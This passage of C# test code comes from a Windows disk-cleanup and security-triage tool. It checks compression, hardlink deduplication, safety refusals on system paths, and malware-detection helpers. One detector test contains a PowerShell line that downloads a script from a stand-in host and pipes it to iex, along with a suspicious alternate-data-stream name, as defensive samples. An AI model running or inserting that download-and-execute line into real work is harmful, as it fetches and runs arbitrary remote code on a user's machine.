            string randDir = Path.Combine(sandbox, "wof_incompressible");
            Directory.CreateDirectory(compDir);
            Directory.CreateDirectory(randDir);

            // Сжимаемый текстовый файл (256 КБ повторяющихся строк)
            StringBuilder sb = new StringBuilder(262144);
            for (int i = 0; i < 4096; i++)
            {
                sb.Append("DiskTriage_WOF_Compressible_Line_00000000000000000000000000000\r\n");
            }
            File.WriteAllText(Path.Combine(compDir, "repeatable.txt"), sb.ToString(), Encoding.UTF8);

            // Несжимаемый псевдослучайный файл (256 КБ)
            byte[] randomData = new byte[256 * 1024];
            new Random(20260417).NextBytes(randomData);
            File.WriteAllBytes(Path.Combine(randDir, "random_payload.dat"), randomData);

            CompressionEstimate compEst = WofFolderCompressor.EstimateCompression(compDir, CancellationToken.None);
            if (compEst.SampledFiles < 1 || compEst.EstimatedRatio < 0.30 || !compEst.Recommended)
            {
                throw new Exception(string.Format("EstimateCompression должен рекомендовать сжатие текстового файла (ratio={0:F2}, sampled={1}).",
                    compEst.EstimatedRatio, compEst.SampledFiles));
            }

            CompressionEstimate randEst = WofFolderCompressor.EstimateCompression(randDir, CancellationToken.None);
            if (randEst.SampledFiles < 1 || randEst.EstimatedRatio > 0.15 || randEst.Recommended)
            {
                throw new Exception(string.Format("EstimateCompression не должен рекомендовать сжатие случайных данных (ratio={0:F2}, rec={1}).",
                    randEst.EstimatedRatio, randEst.Recommended));
            }

            string reason;
            if (!WofFolderCompressor.IsFolderBlockedForCompression(@"C:\Windows\System32", out reason))
            {
                throw new Exception("IsFolderBlockedForCompression обязан блокировать C:\\Windows\\System32!");
            }
            if (!WofFolderCompressor.IsFolderBlockedForCompression(@"C:\", out reason))
            {
                throw new Exception("IsFolderBlockedForCompression обязан блокировать корень диска C:\\!");
            }
            if (WofFolderCompressor.IsFolderBlockedForCompression(compDir, out reason))
            {
                throw new Exception("IsFolderBlockedForCompression ошибочно заблокировал папку в песочнице: " + reason);
            }
        }

        private static void TestHardlinkDeduplicator(string sandbox)
        {
            string hlDir = Path.Combine(sandbox, "hardlink_dedupe_test");
            Directory.CreateDirectory(hlDir);

            byte[] content = new byte[16384];
            for (int i = 0; i < content.Length; i++)
            {
                content[i] = (byte)((i * 73 + 19) & 0xFF);
            }

            string origPath = Path.Combine(hlDir, "orig.bin");
            string copyPath = Path.Combine(hlDir, "copy.bin");
            File.WriteAllBytes(origPath, content);
            File.WriteAllBytes(copyPath, content);

            uint v1, l1, v2, l2;
            ulong idx1, idx2;
            if (!NativeWin32.TryGetFileIdentity(origPath, out v1, out idx1, out l1) ||
                !NativeWin32.TryGetFileIdentity(copyPath, out v2, out idx2, out l2))
            {
                throw new Exception("Не удалось получить FileIndex тестовых файлов до hardlink.");
            }
            if (idx1 == idx2)
            {
                throw new Exception("Два отдельных тестовых файла не должны иметь одинаковый FileIndex до связывания.");
            }

            DuplicateGroup group = new DuplicateGroup();
            group.SizeBytes = content.Length;
            group.Files.Add(new DuplicateFileEntry { Path = origPath, SizeBytes = content.Length, IsRecommendedOriginal = true, IsSelectedForRecycle = false });
            group.Files.Add(new DuplicateFileEntry { Path = copyPath, SizeBytes = content.Length, IsRecommendedOriginal = false, IsSelectedForRecycle = true });

            string journalPath = Path.Combine(sandbox, "t30_hardlink_journal.csv");
            HardlinkDedupeResult res;
            using (CleanJournalWriter journal = new CleanJournalWriter(journalPath))
            {
                res = HardlinkDeduplicator.DeduplicateGroupWithHardlinks(group, CancellationToken.None, journal);
            }

            if (!res.Success || res.LinkedCount != 1 || res.SavedBytes != content.Length)
            {
                throw new Exception(string.Format("HardlinkDeduplicator завершился неверно: success={0}, linked={1}, saved={2}, msg={3}",
                    res.Success, res.LinkedCount, res.SavedBytes, res.Message));
            }

            if (!NativeWin32.TryGetFileIdentity(origPath, out v1, out idx1, out l1) ||
                !NativeWin32.TryGetFileIdentity(copyPath, out v2, out idx2, out l2))
            {
                throw new Exception("Не удалось получить FileIndex после hardlink.");
            }
            if (v1 != v2 || idx1 != idx2 || l1 < 2)
            {
                throw new Exception(string.Format("Файлы не связаны общим FileIndex (idx1={0}, idx2={1}, links={2}).", idx1, idx2, l1));
            }

            byte[] verifyBytes = File.ReadAllBytes(copyPath);
            if (verifyBytes.Length != content.Length || verifyBytes[0] != content[0] || verifyBytes[content.Length - 1] != content[content.Length - 1])
            {
                throw new Exception("Содержимое файла повреждено после hardlink-связывания!");
            }

            if (!File.Exists(journalPath) || File.ReadAllText(journalPath, Encoding.UTF8).IndexOf("copy.bin", StringComparison.OrdinalIgnoreCase) < 0)
            {
                throw new Exception("CSV-журнал не содержит записи о hardlink-связывании.");
            }

            // Отказ на Red-Zone
            DuplicateGroup redGroup = new DuplicateGroup();
            redGroup.SizeBytes = content.Length;
            redGroup.Files.Add(new DuplicateFileEntry { Path = @"C:\Windows\System32\cmd.exe", SizeBytes = content.Length, IsRecommendedOriginal = true });
            redGroup.Files.Add(new DuplicateFileEntry { Path = copyPath, SizeBytes = content.Length, IsSelectedForRecycle = true });
            HardlinkDedupeResult redRes = HardlinkDeduplicator.DeduplicateGroupWithHardlinks(redGroup, CancellationToken.None, null);
            if (redRes.Success || redRes.LinkedCount != 0)
            {
                throw new Exception("HardlinkDeduplicator обязан отказывать на путях Red-Zone!");
            }
        }

        private static void TestHiddenSpaceHunter(string sandbox)
        {
            string enMock =
                "Usn Journal ID   : 0x01d9000000000000\r\n" +
                "First Usn        : 0x0000000001000000\r\n" +
                "Next Usn         : 0x0000000003000000\r\n" +
                "Maximum Size     : 0x0000000004000000\r\n";
            UsnJournalInfo enInfo = HiddenSpaceHunter.ParseFsutilUsnOutput(enMock, "C:");
            if (!enInfo.Available || enInfo.CurrentSizeBytes != 0x02000000L || enInfo.MaxSizeBytes != 0x04000000L)
            {
                throw new Exception("ParseFsutilUsnOutput неверно распарсил EN вывод fsutil.");
            }

            string ruMock =
                "Идентификатор журнала USN : 0x01d9000000000000\r\n" +
                "Первый USN                : 0x0000000000100000\r\n" +
                "Следующий USN             : 0x0000000000500000\r\n" +
                "Максимальный размер       : 0x0000000002000000\r\n";
            UsnJournalInfo ruInfo = HiddenSpaceHunter.ParseFsutilUsnOutput(ruMock, "C:");
            if (!ruInfo.Available || ruInfo.CurrentSizeBytes != 0x00400000L || ruInfo.MaxSizeBytes != 0x02000000L)
            {
                throw new Exception("ParseFsutilUsnOutput неверно распарсил RU вывод fsutil.");
            }

            // FindOrphanedProfilesInDir
            string fakeUsers = Path.Combine(sandbox, "fake_users_dir");
            string pubDir = Path.Combine(fakeUsers, "Public");
            string defDir = Path.Combine(fakeUsers, "Default");
            string regDir = Path.Combine(fakeUsers, "RegisteredUser");
            string orphanDir = Path.Combine(fakeUsers, "OldAccount.OLD");
            Directory.CreateDirectory(pubDir);
            Directory.CreateDirectory(defDir);
            Directory.CreateDirectory(regDir);
            Directory.CreateDirectory(orphanDir);
            File.WriteAllBytes(Path.Combine(orphanDir, "leftover.dat"), new byte[4096]);

            HashSet<string> registered = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            registered.Add(regDir);

            List<OrphanedProfileEntry> orphans = HiddenSpaceHunter.FindOrphanedProfilesInDir(fakeUsers, registered);
            if (orphans.Count != 1 || !string.Equals(orphans[0].FolderName, "OldAccount.OLD", StringComparison.OrdinalIgnoreCase) || orphans[0].SizeBytes != 4096)
            {
                throw new Exception("FindOrphanedProfilesInDir должен найти ровно 1 осиротевший профиль OldAccount.OLD (найдено: " + orphans.Count + ").");
            }

            // BuildDiskpartCompactScript
            string script = HiddenSpaceHunter.BuildDiskpartCompactScript(@"C:\WSL\Ubuntu\ext4.vhdx");
            if (script.IndexOf("select vdisk file=\"C:\\WSL\\Ubuntu\\ext4.vhdx\"", StringComparison.OrdinalIgnoreCase) < 0 ||
                script.IndexOf("attach vdisk readonly", StringComparison.OrdinalIgnoreCase) < 0 ||
                script.IndexOf("compact vdisk", StringComparison.OrdinalIgnoreCase) < 0 ||
                script.IndexOf("detach vdisk", StringComparison.OrdinalIgnoreCase) < 0)
            {
                throw new Exception("BuildDiskpartCompactScript сформировал неполный сценарий diskpart: " + script);
            }
        }

        private static void TestProcessFreezerAndAclResetterGuards(string sandbox)
        {
            string reason;
            // 1. Папка -> отказ
            if (AclResetter.CanResetFileAcl(sandbox, out reason))
            {
                throw new Exception("CanResetFileAcl обязан отказывать на папку!");
            }
            // 2. Системный файл -> отказ
            if (AclResetter.CanResetFileAcl(@"C:\Windows\System32\cmd.exe", out reason))
            {
                throw new Exception("CanResetFileAcl обязан отказывать на C:\\Windows\\System32\\cmd.exe!");
            }
            // 3. Файл на Desktop -> отказ
            string desktopFile = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.DesktopDirectory), "guard_acl_test.txt");
            if (AclResetter.CanResetFileAcl(desktopFile, out reason))
            {
                throw new Exception("CanResetFileAcl обязан отказывать на путь в Desktop!");
            }
            // 4. Несуществующий файл -> отказ
            string missingFile = Path.Combine(sandbox, "nonexistent_acl_999.bin");
            if (AclResetter.CanResetFileAcl(missingFile, out reason))
            {
                throw new Exception("CanResetFileAcl обязан отказывать на несуществующий файл!");
            }

            // 5. ProcessFreezer.FreezeCluster игнорирует PID <= 4 и собственный PID (никого не замораживает!)
            int selfPid = Process.GetCurrentProcess().Id;
            List<int> protectedPids = new List<int> { 0, 4, selfPid };
            using (FrozenProcessCluster cluster = ProcessFreezer.FreezeCluster(protectedPids, 1000))
            {
                if (cluster == null || cluster.Entries.Count != 0)
                {
                    throw new Exception("ProcessFreezer.FreezeCluster не должен замораживать PID <= 4 и собственный PID!");
                }
            }
        }

        private static void TestNetworkTelemetryAndFileReputation(string sandbox)
        {
            string[] privIps = new string[] { "127.0.0.1", "10.0.0.1", "192.168.1.1", "172.16.0.1" };
            for (int i = 0; i < privIps.Length; i++)
            {
                if (!NetworkTelemetry.IsPrivateOrLoopbackIp(privIps[i]))
                {
                    throw new Exception("IsPrivateOrLoopbackIp должен вернуть true для " + privIps[i]);
                }
            }

            string[] pubIps = new string[] { "8.8.8.8", "185.220.101.1" };
            for (int i = 0; i < pubIps.Length; i++)
            {
                if (NetworkTelemetry.IsPrivateOrLoopbackIp(pubIps[i]))
                {
                    throw new Exception("IsPrivateOrLoopbackIp должен вернуть false для " + pubIps[i]);
                }
            }

            string samplePath = Path.Combine(sandbox, "reputation_sample.bin");
            File.WriteAllText(samplePath, "DiskTriage v6.0.0 FileReputation test payload", Encoding.UTF8);
            FileReputationInfo info = FileReputation.InspectFile(samplePath);
            if (info == null || string.IsNullOrEmpty(info.Sha256) || info.Sha256.Length != 64)
            {
                throw new Exception("FileReputation.InspectFile не вернул валидный 64-hex SHA-256.");
            }
            for (int i = 0; i < info.Sha256.Length; i++)
            {
                char c = info.Sha256[i];
                bool isHex = (c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F');
                if (!isHex)
                {
                    throw new Exception("SHA-256 содержит не-hex символ: " + c);
                }
            }
            if (!string.Equals(info.VirusTotalUrl, "https://www.virustotal.com/gui/file/" + info.Sha256, StringComparison.Ordinal))
            {
                throw new Exception("Неверный VirusTotalUrl: " + info.VirusTotalUrl);
            }

            byte[] zeros = new byte[4096];
            double zeroEntropy = FileReputation.CalculateShannonEntropy(zeros, zeros.Length);
            if (zeroEntropy > 0.001)
            {
                throw new Exception("Энтропия нулевого буфера должна быть ≈ 0.0, получено: " + zeroEntropy);
            }

            byte[] rndBuf = new byte[65536];
            new Random(98765).NextBytes(rndBuf);
            double rndEntropy = FileReputation.CalculateShannonEntropy(rndBuf, rndBuf.Length);
            if (rndEntropy <= 7.5)
            {
                throw new Exception("Энтропия псевдослучайного буфера должна быть > 7.5, получено: " + rndEntropy);
            }
        }

        private static void TestSecurityTriageDeepChecks(string sandbox)
        {
            string reason;
            if (!SecurityTriage.AnalyzePowerShellProfileContent("(New-Object Net.WebClient).DownloadString('http://x.test/a.ps1') | iex", out reason) ||
                string.IsNullOrEmpty(reason))
            {
                throw new Exception("AnalyzePowerShellProfileContent должен ловить DownloadString / iex.");
            }
            if (SecurityTriage.AnalyzePowerShellProfileContent("Set-Alias ll Get-ChildItem\r\nWrite-Host 'OK'", out reason))
            {
                throw new Exception("AnalyzePowerShellProfileContent дал ложное срабатывание на безобидный Set-Alias: " + reason);
            }

            if (!SecurityTriage.IsTrustedDnsServer("8.8.8.8") || !SecurityTriage.IsTrustedDnsServer("192.168.1.1"))
            {
                throw new Exception("IsTrustedDnsServer должен доверять 8.8.8.8 и 192.168.1.1.");
            }
            if (SecurityTriage.IsTrustedDnsServer("185.220.101.1"))
            {
                throw new Exception("IsTrustedDnsServer не должен доверять стороннему внешнему IP 185.220.101.1.");
            }

            if (!SecurityTriage.IsWhitelistedAdsStream(":Zone.Identifier:$DATA"))
            {
                throw new Exception("IsWhitelistedAdsStream должен пропускать :Zone.Identifier:$DATA.");
            }
            if (SecurityTriage.IsWhitelistedAdsStream(":evil.exe:$DATA"))
            {
                throw new Exception("IsWhitelistedAdsStream не должен пропускать :evil.exe:$DATA.");
            }

            // Реальный NTFS ADS в песочнице
            string adsHost = Path.Combine(sandbox, "ads_host_file.txt");
            File.WriteAllText(adsHost, "normal_host_content", Encoding.UTF8);
            try
            {
                string cmdOut;
                int code = SystemInspectors.RunProcessCapture("cmd.exe", "/c echo hidden_ads_payload> \"" + adsHost + ":test.txt\"", 5000, out cmdOut);
                if (code != 0)
                {
                    throw new Exception("Не удалось создать тестовый NTFS ADS в песочнице: " + cmdOut);
                }

                List<AdsStreamEntry> streams = SecurityTriage.EnumerateAdsStreams(adsHost);
                bool foundTestStream = false;
                for (int i = 0; i < streams.Count; i++)
                {
                    if (streams[i].StreamName.IndexOf("test.txt", StringComparison.OrdinalIgnoreCase) >= 0 &&
                        streams[i].SizeBytes > 0)
                    {
                        foundTestStream = true;
                        break;
                    }
                }
                if (!foundTestStream)
                {
                    throw new Exception("EnumerateAdsStreams не обнаружил созданный поток :test.txt:$DATA в песочнице.");
                }
            }
            finally
            {
                try { if (File.Exists(adsHost)) File.Delete(adsHost); } catch { }
            }
        }

        private static void TestTrustStoreV6RoundTrip(string sandbox)
        {
            SecurityRemediationKind[] v6Kinds = new SecurityRemediationKind[]
            {
                SecurityRemediationKind.RemoveComHijack,
                SecurityRemediationKind.DisablePowerShellProfile,
                SecurityRemediationKind.RemoveActiveSetup,
                SecurityRemediationKind.RemoveLogonScript,
                SecurityRemediationKind.RestoreDefenseSetting,
                SecurityRemediationKind.ResetDnsToDhcp,
                SecurityRemediationKind.RemoveUserRootCert,
                SecurityRemediationKind.DeleteAdsStream,
                SecurityRemediationKind.ResetFileAclAndQuarantine
            };

            List<string> expectedKeys = new List<string>();
            for (int i = 0; i < v6Kinds.Length; i++)
            {
                if (!TrustStore.IsTrustableKind(v6Kinds[i]))
                {
                    throw new Exception("TrustStore.IsTrustableKind должен разрешать v6 вид: " + v6Kinds[i]);
                }

                SecurityFinding f = new SecurityFinding();
                f.RemediationKind = v6Kinds[i];
                f.RemediationTarget = "V6Target_" + i;
                f.RemediationSubTarget = "V6Sub_" + i;
                string key = TrustStore.BuildKey(f);
                if (string.IsNullOrEmpty(key))
                {
                    throw new Exception("TrustStore.BuildKey вернул пустой ключ для " + v6Kinds[i]);
                }
                expectedKeys.Add(key);
            }

            string trustIni = Path.Combine(sandbox, "trust_v6_test.ini");
            TrustStore.Save(trustIni, expectedKeys);
            HashSet<string> loaded = TrustStore.Load(trustIni);

            if (loaded.Count != expectedKeys.Count)
            {
                throw new Exception("TrustStore v6 round-trip: ожидалось " + expectedKeys.Count + " записей, загружено: " + loaded.Count);
            }
            for (int i = 0; i < expectedKeys.Count; i++)
            {
                if (!loaded.Contains(expectedKeys[i]))
                {
                    throw new Exception("TrustStore v6 round-trip потерял ключ: " + expectedKeys[i]);
                }
            }
        }

        private static void CleanupSandboxSafe(string sandbox, string junctionPath)
        {
            if (!string.IsNullOrEmpty(junctionPath) && NativeWin32.ExistsSafe(junctionPath))
            {
                try
                {
                    string tmp;
                    SystemInspectors.RunProcessCapture("cmd.exe", "/c rmdir \"" + junctionPath + "\"", 5000, out tmp);
                }
                catch
                {
                }
            }

            if (Directory.Exists(sandbox))
            {
                try
                {
                    Directory.Delete(sandbox, true);
                }
                catch
                {
                }
            }
        }
    }
}
